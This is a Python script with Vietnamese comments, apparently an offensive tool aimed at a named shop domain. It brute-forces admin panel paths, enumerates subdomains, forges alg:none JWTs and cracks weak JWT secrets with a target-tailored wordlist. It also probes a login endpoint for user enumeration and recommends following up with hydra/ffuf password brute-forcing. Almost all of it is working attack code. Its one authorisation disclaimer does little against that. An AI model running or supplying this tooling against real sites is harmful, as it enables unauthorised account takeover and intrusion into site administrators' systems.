#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
admin_hunt.py - Tìm panel quản trị + phân tích JWT + kiểm tra login.
Chỉ chạy trên hệ thống bạn được phép kiểm thử.

  --subs   Liệt kê subdomain qua crt.sh (passive, không chạm target)
  --paths  Dò đường dẫn admin
  --jwt    Decode token, thử alg:none, brute secret yếu
  --login  Kiểm tra login có lộ user tồn tại không

Ví dụ:
  python3 admin_hunt.py --base https://shop247vn.com --subs --paths
  python3 admin_hunt.py --jwt "eyJhbGciOi..."
  python3 admin_hunt.py --base https://shop247vn.com --login /api/login --user admin
"""
import argparse
import base64
import concurrent.futures
import hashlib
import hmac
import json
import sys
import time
import urllib.parse

try:
    import requests
except ImportError:
    sys.exit("Thiếu requests. Cài: pip install requests")

import urllib3
urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

ADMIN_PATHS = [
    "admin", "admin/", "admin/index.php", "admin/login", "admin/login.php",
    "admin/dashboard", "administrator", "administrator/index.php",
    "quantri", "quan-tri", "quantri/login", "admincp", "admincp/",
    "cp", "cpanel", "panel", "manage", "manager", "dashboard", "backend",
    "admin1", "admin2", "admin_area", "adminarea", "adminpanel",
    "wp-admin", "wp-login.php", "wp-json/wp/v2/users",
    "user/login", "login", "dang-nhap", "auth/login",
    "site-admin", "sysadmin", "webadmin", "moderator", "staff",
    "api/admin", "api/admin/login", "api/admin/users", "api/admin/orders",
    "api/admin/products", "api/admin/dashboard", "api/admin/settings",
    "admin/api", "admin/api/users", "admin/users", "admin/orders",
    "adminer.php", "phpmyadmin", "pma", "myadmin",
    "horizon", "telescope", "nova", "log-viewer", "clockwork",
    "actuator", "actuator/env", "actuator/mappings",
]

JWT_WORDS = [
    "secret", "secretkey", "secret_key", "jwt", "jwtsecret", "jwt_secret",
    "changeme", "password", "password123", "123456", "12345678", "admin",
    "admin123", "root", "test", "dev", "development", "production",
    "shop247vn", "shop247", "shop247vn.com", "shop", "laravel", "laravel_key",
    "app_key", "APP_KEY", "your_secret_key", "mysecret", "my_secret_key",
    "supersecret", "super_secret", "key", "qwerty", "abc123",
    "nodejs", "express", "spring", "springboot", "django-insecure",
    "s3cr3t", "S3cr3tKey", "t0k3n", "token", "access_token", "refresh",
]


def b64d(seg):
    seg += "=" * (-len(seg) % 4)
    try:
        return base64.urlsafe_b64decode(seg)
    except Exception:
        return b""


def b64e(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def jwt_decode(tok, label=""):
    parts = tok.split(".")
    print("\n=== JWT %s ===" % label)
    if len(parts) < 2:
        print("  [-] Không phải JWT")
        return None
    try:
        hdr = json.loads(b64d(parts[0]) or b"{}")
        pl = json.loads(b64d(parts[1]) or b"{}")
    except Exception:
        print("  [-] Decode lỗi")
        return None
    print("  header :", json.dumps(hdr, ensure_ascii=False))
    print("  payload:", json.dumps(pl, ensure_ascii=False))
    for k in ("role", "roles", "is_admin", "admin", "scope", "permissions",
              "user_id", "uid", "sub"):
        if k in pl:
            print("  [!] field phân quyền:", k, "=", pl[k])
    return parts[0] + "." + parts[1]


def jwt_alg_none(signed):
    print("\n--- Thử alg:none ---")
    try:
        h = json.loads(base64.urlsafe_b64decode(signed.split(".")[0] + "=="))
    except Exception:
        h = {"typ": "JWT"}
    payload = signed.split(".")[1]
    for alg in ("none", "None", "NONE", "nOnE"):
        forged = b64e(json.dumps({"alg": alg, "typ": h.get("typ", "JWT")}).encode()) + "." + payload + "."
        print("  forged:", forged[:100] + "...")
    print("  => Dán token forged vào request admin, nếu 200 là lỗi nghiêm trọng.")


def jwt_crack(signed, wordlist):
    print("\n--- Brute secret HMAC (%d từ) ---" % len(wordlist))
    parts = signed.split(".")
    if len(parts) != 3:
        print("  [-] Không đủ 3 phần, bỏ qua")
        return
    signing_input = (parts[0] + "." + parts[1]).encode()
    sig = parts[2]
    for w in wordlist:
        for alg in ("sha256", "sha384", "sha512"):
            mac = hmac.new(w.encode(), signing_input, getattr(hashlib, alg)).digest()
            if b64e(mac) == sig:
                print("  [!!!] TÌM RA SECRET: %r (HS%s)" % (w, alg[3:]))
                return
    print("  [-] Không khớp wordlist. Dùng hashcat -m 16500 với rockyou nếu cần.")


def get_subs(domain):
    print("\n=== Subdomain qua crt.sh (passive) ===")
    found = set()
    for q in ("%25." + domain, domain):
        url = "https://crt.sh/?q=%s&output=json" % q
        try:
            r = requests.get(url, timeout=30, headers={"User-Agent": UA})
            if r.status_code != 200:
                print("  [-] crt.sh trả", r.status_code)
                continue
            for row in r.json():
                for name in (row.get("name_value") or "").splitlines():
                    name = name.strip().lower().lstrip("*.")
                    if name.endswith(domain):
                        found.add(name)
        except Exception as e:
            print("  [-] crt.sh lỗi:", str(e)[:100])
    if not found:
        print("  (không thấy subdomain nào lộ qua cert)")
    for x in sorted(found):
        print("  ", x)
    return sorted(found)


def alive(url):
    try:
        r = requests.get(url, timeout=10, headers={"User-Agent": UA},
                         allow_redirects=False, verify=False)
        return r.status_code, len(r.content or b""), r.headers.get("location", "")
    except Exception:
        return None, 0, ""


def hunt_paths(base, threads=10):
    print("\n=== Dò đường dẫn admin (%d) ===" % len(ADMIN_PATHS))

    def one(p):
        url = base.rstrip("/") + "/" + p
        code, ln, loc = alive(url)
        if code is None:
            return None
        if code in (200, 401, 403, 500):
            return (code, p, url, ln, loc)
        if code in (301, 302) and ("login" in loc.lower() or "admin" in loc.lower()):
            return (code, p, url, ln, loc)
        return None

    hits = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
        for res in ex.map(one, ADMIN_PATHS):
            if res:
                hits.append(res)
    for code, p, url, ln, loc in sorted(hits, key=lambda x: x[0] != 200):
        print("  %-5s %-38s len=%-6d %s" % (code, p, ln, loc[:60]))
    if not hits:
        print("  (không thấy gì — thử subdomain admin./cms./dev. ở bước --subs)")
    return hits


def post_login(url, user, pw):
    for body in ({"username": user, "password": pw},
                 {"email": user, "password": pw},
                 {"user": user, "pass": pw},
                 {"account": user, "password": pw}):
        try:
            r = requests.post(url, json=body, timeout=12,
                              headers={"User-Agent": UA,
                                       "Content-Type": "application/json"},
                              verify=False, allow_redirects=False)
            return (r.status_code, (r.text or "").replace("\n", " ")[:300])
        except Exception:
            continue
    return None


def login_probe(base, path, user, password):
    print("\n=== Thử login + kiểm tra lộ user tồn tại ===")
    url = base.rstrip("/") + path
    print("  [1] user không tồn tại:")
    r1 = post_login(url, "khong_ton_tai_%d" % int(time.time()), "x" * 12)
    if r1:
        print("     ", r1[0], r1[1][:160])
    time.sleep(0.6)
    print("  [2] user có thể tồn tại (%s):" % user)
    r2 = post_login(url, user, "sai_mat_khau_" + str(int(time.time())))
    if r2:
        print("     ", r2[0], r2[1][:160])
    if r1 and r2:
        if r1[1] != r2[1] or r1[0] != r2[0]:
            print("  [!!!] Response KHÁC NHAU => lộ user tồn tại (user enumeration).")
        else:
            print("  [-] Response giống nhau => không lộ user.")
        print("  => Nếu lộ, brute password qua ffuf/hydra với list mật khẩu VN hay dùng")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=None)
    ap.add_argument("--subs", action="store_true")
    ap.add_argument("--paths", action="store_true")
    ap.add_argument("--jwt", default=None)
    ap.add_argument("--login", default=None, help="path login, vd /api/login")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--threads", type=int, default=10)
    a = ap.parse_args()

    if a.jwt:
        signed = jwt_decode(a.jwt)
        if signed:
            jwt_alg_none(signed)
            jwt_crack(a.jwt, JWT_WORDS)
        return

    if not a.base:
        sys.exit("Cần --base hoặc --jwt")
    base = a.base if a.base.startswith("http") else "https://" + a.base
    host = urllib.parse.urlparse(base).hostname

    if a.subs:
        get_subs(host)
    if a.paths or not any([a.subs, a.login]):
        hunt_paths(base, a.threads)
    if a.login:
        login_probe(base, a.login, a.user, a.password)


if __name__ == "__main__":
    main()
